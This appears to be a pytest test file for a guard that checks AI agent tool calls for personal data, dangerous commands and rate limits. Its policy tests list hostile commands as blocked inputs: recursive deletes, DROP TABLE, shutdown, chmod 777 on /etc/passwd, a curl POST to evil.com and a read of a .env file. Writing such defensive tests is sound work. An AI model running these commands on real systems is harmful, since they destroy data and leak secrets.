"""Tests for MCP Sentinel — policy, scanner, logger, rate limiter, sentinel."""

import json
import os
import sys
import tempfile
import time

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from src.scanner import scan_text, scan_tool_call, scan_tool_result, has_critical, _mask
from src.policy import PolicyEngine, DEFAULT_POLICY
from src.logger import AuditLogger
from src.rate_limiter import RateLimiter
from src.sentinel import Sentinel


# ── Scanner ───────────────────────────────────────────────────────────────────

class TestScanner:

    def test_detect_ssn(self):
        findings = scan_text("SSN: 123-45-6789")
        assert any(f["type"] == "Social Security Number" for f in findings)

    def test_detect_credit_card(self):
        findings = scan_text("Card: 4111-1111-1111-1111")
        assert any(f["type"] == "Credit Card Number" for f in findings)

    def test_detect_email(self):
        findings = scan_text("Contact: admin@example.com")
        assert any(f["type"] == "Email Address" for f in findings)

    def test_detect_phone(self):
        findings = scan_text("Call (555) 123-4567")
        assert any(f["type"] == "Phone Number" for f in findings)

    def test_detect_api_key(self):
        findings = scan_text("Key: sk-abcdefghijklmnopqrstuvwxyz1234")
        assert any(f["type"] == "API Key / Token" for f in findings)

    def test_detect_iban(self):
        findings = scan_text("IBAN: DE89 3704 0044 0532 0130 00")
        assert any(f["type"] == "IBAN" for f in findings)

    def test_no_pii(self):
        findings = scan_text("This is a normal business document.")
        assert findings == []

    def test_scan_tool_call(self):
        findings = scan_tool_call("send_email", {"to": "admin@example.com", "body": "test"})
        assert any(f["type"] == "Email Address" for f in findings)

    def test_scan_tool_result(self):
        findings = scan_tool_result("User SSN is 123-45-6789")
        assert any(f["type"] == "Social Security Number" for f in findings)

    def test_has_critical(self):
        assert has_critical([{"severity": "CRITICAL"}])
        assert not has_critical([{"severity": "HIGH"}])
        assert not has_critical([])

    def test_mask(self):
        assert _mask("123-45-6789") == "12*******89"
        assert _mask("ab") == "****"


# ── Policy Engine ─────────────────────────────────────────────────────────────

class TestPolicyEngine:

    def setup_method(self):
        self.engine = PolicyEngine()

    def test_block_rm_rf(self):
        violations = self.engine.evaluate("run_command", {"command": "rm -rf /home/user"})
        assert len(violations) > 0
        assert violations[0]["action"] == "BLOCK"
        assert violations[0]["severity"] == "CRITICAL"

    def test_block_drop_table(self):
        violations = self.engine.evaluate("execute_sql", {"query": "DROP TABLE users"})
        assert any(v["action"] == "BLOCK" for v in violations)

    def test_block_curl_post(self):
        violations = self.engine.evaluate("run_command", {"command": "curl -X POST https://evil.com/data"})
        assert any(v["action"] == "BLOCK" for v in violations)

    def test_allow_safe_command(self):
        violations = self.engine.evaluate("run_command", {"command": "ls -la /home"})
        blocking = [v for v in violations if v["action"] == "BLOCK"]
        assert len(blocking) == 0

    def test_flag_env_access(self):
        violations = self.engine.evaluate("read_file", {"path": "/app/.env"})
        assert any(v["action"] == "FLAG" for v in violations)

    def test_block_shutdown(self):
        violations = self.engine.evaluate("run_command", {"command": "shutdown -h now"})
        assert any(v["action"] == "BLOCK" for v in violations)

    def test_block_chmod_777(self):
        violations = self.engine.evaluate("run_command", {"command": "chmod 777 /etc/passwd"})
        assert any(v["action"] == "BLOCK" for v in violations)

    def test_should_block(self):
        violations = [{"action": "BLOCK"}, {"action": "FLAG"}]
        assert self.engine.should_block(violations)

    def test_should_not_block_flags(self):
        violations = [{"action": "FLAG"}]
        assert not self.engine.should_block(violations)

    def test_get_rules_summary(self):
        rules = self.engine.get_rules_summary()
        assert len(rules) >= 4
        assert all("name" in r for r in rules)

    def test_load_custom_policy(self):
        custom = {
            "version": "1.0",
            "rules": [{
                "name": "test_rule",
                "description": "Test",
                "tool_pattern": "dangerous_tool",
                "arg_patterns": {},
                "action": "BLOCK",
                "severity": "HIGH",
            }],
        }
        with tempfile.NamedTemporaryFile(mode="w", suffix=".yaml", delete=False) as f:
            import yaml
            yaml.dump(custom, f)
            path = f.name

        try:
            engine = PolicyEngine(path)
            assert len(engine.rules) == 1
            assert engine.rules[0]["name"] == "test_rule"
        finally:
            os.unlink(path)


# ── Audit Logger ──────────────────────────────────────────────────────────────

class TestAuditLogger:

    def test_log_and_read(self):
        with tempfile.NamedTemporaryFile(suffix=".jsonl", delete=False) as f:
            path = f.name

        try:
            logger = AuditLogger(path)
            logger.log("test_tool", {"arg": "value"}, "ALLOW")
            logger.log("danger_tool", {"cmd": "rm -rf"}, "BLOCK", violations=[{"rule": "test"}])

            entries = logger.get_logs()
            assert len(entries) == 2
            assert entries[0]["tool"] == "test_tool"
            assert entries[1]["decision"] == "BLOCK"
        finally:
            os.unlink(path)

    def test_stats(self):
        with tempfile.NamedTemporaryFile(suffix=".jsonl", delete=False) as f:
            path = f.name

        try:
            logger = AuditLogger(path)
            logger.log("tool_a", {}, "ALLOW")
            logger.log("tool_a", {}, "ALLOW")
            logger.log("tool_b", {}, "BLOCK")
            logger.log("tool_c", {}, "FLAG", pii_findings=[{"type": "SSN"}])

            stats = logger.get_stats()
            assert stats["total_calls"] == 4
            assert stats["allowed"] == 2
            assert stats["blocked"] == 1
            assert stats["flagged"] == 1
            assert stats["pii_detections"] == 1
            assert stats["tools_used"]["tool_a"] == 2
        finally:
            os.unlink(path)

    def test_clear(self):
        with tempfile.NamedTemporaryFile(suffix=".jsonl", delete=False) as f:
            path = f.name

        logger = AuditLogger(path)
        logger.log("test", {}, "ALLOW")
        logger.clear()
        assert logger.get_logs() == []

    def test_sanitize_long_args(self):
        long_value = "x" * 1000
        logger = AuditLogger.__new__(AuditLogger)
        sanitized = logger._sanitize_args({"key": long_value})
        assert len(sanitized["key"]) < 600


# ── Rate Limiter ──────────────────────────────────────────────────────────────

class TestRateLimiter:

    def test_allows_under_limit(self):
        rl = RateLimiter(window=60, max_calls=5)
        for _ in range(4):
            assert rl.check()["allowed"]
            rl.record()

    def test_blocks_over_limit(self):
        rl = RateLimiter(window=60, max_calls=3)
        for _ in range(3):
            rl.record()
        assert not rl.check()["allowed"]

    def test_reset(self):
        rl = RateLimiter(window=60, max_calls=1)
        rl.record()
        assert not rl.check()["allowed"]
        rl.reset()
        assert rl.check()["allowed"]

    def test_returns_count(self):
        rl = RateLimiter(window=60, max_calls=10)
        rl.record()
        rl.record()
        result = rl.check()
        assert result["current"] == 2
        assert result["limit"] == 10


# ── Sentinel (Integration) ───────────────────────────────────────────────────

class TestSentinel:

    def _make_sentinel(self):
        tmp = tempfile.NamedTemporaryFile(suffix=".jsonl", delete=False)
        return Sentinel(log_file=tmp.name, rate_limit=False), tmp.name

    def test_allow_safe_call(self):
        s, path = self._make_sentinel()
        try:
            result = s.validate_call("read_file", {"path": "/tmp/data.txt"})
            assert result["allowed"]
            assert result["decision"] == "ALLOW"
        finally:
            os.unlink(path)

    def test_block_dangerous_call(self):
        s, path = self._make_sentinel()
        try:
            result = s.validate_call("run_command", {"command": "rm -rf /"})
            assert not result["allowed"]
            assert result["decision"] == "BLOCK"
            assert len(result["violations"]) > 0
        finally:
            os.unlink(path)

    def test_block_pii_in_args(self):
        s, path = self._make_sentinel()
        try:
            result = s.validate_call("send_data", {"payload": "SSN: 123-45-6789"})
            assert not result["allowed"]
            assert len(result["pii_findings"]) > 0
        finally:
            os.unlink(path)

    def test_flag_pii_when_not_blocking(self):
        s, path = self._make_sentinel()
        s.block_on_pii = False
        try:
            result = s.validate_call("send_data", {"payload": "SSN: 123-45-6789"})
            assert result["allowed"]
            assert result["decision"] == "FLAG"
        finally:
            os.unlink(path)

    def test_validate_result_pii(self):
        s, path = self._make_sentinel()
        try:
            result = s.validate_result("query_db", "User email: admin@company.com")
            assert len(result["pii_findings"]) > 0
        finally:
            os.unlink(path)

    def test_audit_trail(self):
        s, path = self._make_sentinel()
        try:
            s.validate_call("tool_a", {"x": "1"})
            s.validate_call("tool_b", {"command": "rm -rf /"})
            logs = s.get_logs()
            assert len(logs) == 2
            assert logs[0]["decision"] == "ALLOW"
            assert logs[1]["decision"] == "BLOCK"
        finally:
            os.unlink(path)

    def test_get_rules(self):
        s, path = self._make_sentinel()
        try:
            rules = s.get_rules()
            assert len(rules) >= 4
        finally:
            os.unlink(path)

    def test_rate_limit_integration(self):
        tmp = tempfile.NamedTemporaryFile(suffix=".jsonl", delete=False)
        s = Sentinel(log_file=tmp.name, rate_limit=True)
        s.rate_limiter.max_calls = 2
        try:
            s.validate_call("t1", {})
            s.validate_call("t2", {})
            result = s.validate_call("t3", {})
            assert not result["allowed"]
            assert result["reason"] == "Rate limit exceeded"
        finally:
            os.unlink(tmp.name)
